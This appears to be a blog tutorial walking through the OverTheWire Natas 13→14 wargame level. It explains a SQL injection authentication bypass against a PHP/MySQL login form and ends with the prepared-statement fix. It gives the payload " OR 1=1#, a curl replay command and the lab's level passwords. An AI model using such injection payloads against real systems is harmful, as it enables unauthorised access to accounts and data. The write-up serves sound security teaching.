---
title: "OverTheWire Natas — Level 13 → 14"
description: "A step by step tutorial for OverTheWire Natas Level 13 → 14."
pubDate: "2024-03-09"
slug: "overTheWire-Natas-Level-13-to-14"
category: "Web"
series: "natas"
seriesOrder: 14
difficulty: "Intermediate"
tags: ["overthewire", "web", "php", "sql-injection", "auth-bypass"]
officialUrl: "https://overthewire.org/wargames/natas/natas14.html"
comments: true
readingTime: 4
---

## Login

URL: <http://natas14.natas.labs.overthewire.org>  
Credentials: **natas14: z3UYcr4v4uBpeX8f7EZbMHlzK4UR2XtQ**

```bash
# Using curl (optional):
curl -u natas14:z3UYcr4v4uBpeX8f7EZbMHlzK4UR2XtQ http://natas14.natas.labs.overthewire.org/
```

---

## Task

This level introduces our first database-backed challenge: a **login form** powered by MySQL. Reading the source code immediately shows raw string concatenation of user input straight into a SQL `SELECT` statement.

---

## A little bit of Theory

Source snippet:

```php
$query = "SELECT * from users where username=\"".$_REQUEST["username"]."\" and password=\"".$_REQUEST["password"]."\"";
```

When PHP sends `$query` to MySQL, the database engine receives a **single flat string**—it has zero way to tell which characters were written by the developer and which characters arrived from `$_REQUEST["username"]`. Whenever user input contains the string delimiter (`"`), it breaks out of the data literal and enters SQL syntax context.

### Tokenization & operator precedence

Look at how MySQL parses the normal query versus our injected payload `" OR 1=1#`:

```
Normal query:
  WHERE (username = "user") AND (password = "pass")

Injected (" OR 1=1#):
  WHERE  username = ""  OR  1=1  # " AND password="pass"
         └─────┬─────┘      └┬┘  └──────────┬──────────┘
           false/empty      TRUE     commented out by #
```

Two subtle details make `" OR 1=1#` reliable here:

1. **Double quotes, not single quotes:** The PHP query wraps values in `\"...\"`, so injecting `' OR 1=1#` stays harmlessly inside the double-quoted string literal. You *must* match the query's delimiter (`"`) to escape the literal context. (If you ever test a blind target where you don't have source code, submitting a single `"` vs `'` and watching for SQL syntax errors or changed behavior is how you fingerprint the delimiter.)
2. **Why the `#` comment matters (operator precedence):** In SQL, `AND` binds tighter than `OR`. Without `#`, `username="" OR 1=1 AND password="abc"` parses as `(username="") OR (1=1 AND password="abc")`, which evaluates to `FALSE OR (TRUE AND FALSE) = FALSE` unless a user actually has `""` as their name or `"abc"` as their password! Adding `#` (MySQL's single-line comment token; `-- ` with a trailing space also works) discards the trailing `" AND password="..."` check completely so `WHERE username="" OR 1=1` evaluates to `TRUE` for every row in `users`.

Because the backend only checks whether `mysql_num_rows($res) > 0`—without verifying that the returned row belongs to `natas15` or comparing the password column in PHP—returning *every* row in the table satisfies the condition and prints the `natas15` password immediately. (This is an **in-band** authentication bypass; in Level 15, the app stops printing query success/errors cleanly and forces us into blind inference.)

---

## Solution

1. **Open the login form**
   ![form](/assets/images/natas/level-13-to-14/form.jpg)

2. **Inject into the username field**

   ```
   " OR 1=1#
   ```

   Password field can be anything (`abc`, `test`, doesn’t matter—it gets commented out anyway).

3. **Submit**

   The `WHERE` clause evaluates to true, `mysql_num_rows()` returns `> 0`, and you get:

   ```
   Successful login! The password for natas15 is SdqIqBsFcz3yotlNYErZSZwblkm0lrvx
   ```

   ![success](/assets/images/natas/level-13-to-14/success.jpg)

### Command-line replay with `curl`

If you want to script or verify the bypass without a browser, use `--data-urlencode` so `"`, spaces, and `#` aren't misinterpreted by the shell or as a URL fragment:

```bash
curl -s -u natas14:z3UYcr4v4uBpeX8f7EZbMHlzK4UR2XtQ \
  --data-urlencode 'username=" OR 1=1#' \
  --data-urlencode 'password=abc' \
  http://natas14.natas.labs.overthewire.org/
```

*(Using `-- ` instead of `#` works in MySQL too—just remember MySQL requires at least one space or control character after `--`, unlike `#`.)*

---

## Password

```
SdqIqBsFcz3yotlNYErZSZwblkm0lrvx
```

---

## Troubleshooting

* **Still getting “Access denied”?** → Double-check you used a **double quote** (`"`), not a single quote (`'`), and included spaces around `OR` plus the trailing `#`.
* **Query error?** → Some shells expand `"` or treat `#` as a comment if unquoted. Always inject directly in the **web form**, or wrap arguments in single quotes with `--data-urlencode` in `curl`.
* **Blank page or weird syntax error?** → Try adding a space after `#` (or use `-- ` with a trailing space) if an intervening proxy strips or alters `#`.

---

## Why prepared statements kill this bug class

Input blacklists and ad-hoc escaping (like PHP's deprecated `addslashes()` or legacy `magic_quotes_gpc`) repeatedly fail on edge cases such as unquoted numeric columns (`WHERE id = $id`), `ORDER BY` identifiers, or multibyte character encodings (e.g., GBK `0xbf27` consuming the injected backslash).

The permanent fix is **parameterized queries / prepared statements** (`PDO::prepare()` or `mysqli::prepare()`):

```php
$stmt = $pdo->prepare('SELECT * FROM users WHERE username = ? AND password = ?');
$stmt->execute([$_REQUEST['username'], $_REQUEST['password']]);
```

With prepared statements, the SQL template is sent, parsed, and compiled into an execution plan **before** user values are bound. Any `"`, `OR 1=1`, or `#` inside `$_REQUEST['username']` stays strictly inside a scalar string parameter slot and can never alter the query's syntax tree. For authentication specifically, store salted hashes with `password_hash()` and verify in PHP via `password_verify()` after fetching the single user row by `username`—never compare plaintext passwords inside a `WHERE` clause.

---

**Congrats 🎉** You just performed a classic SQL Injection to bypass login and dumped the password for **natas15**. Next up is a trickier blind SQLi challenge.

---

## Thanks for reading!

Until next time — **Otsumachi!!** 💖☄️✨

![Cinema](/assets/images/advice/cinema.gif)
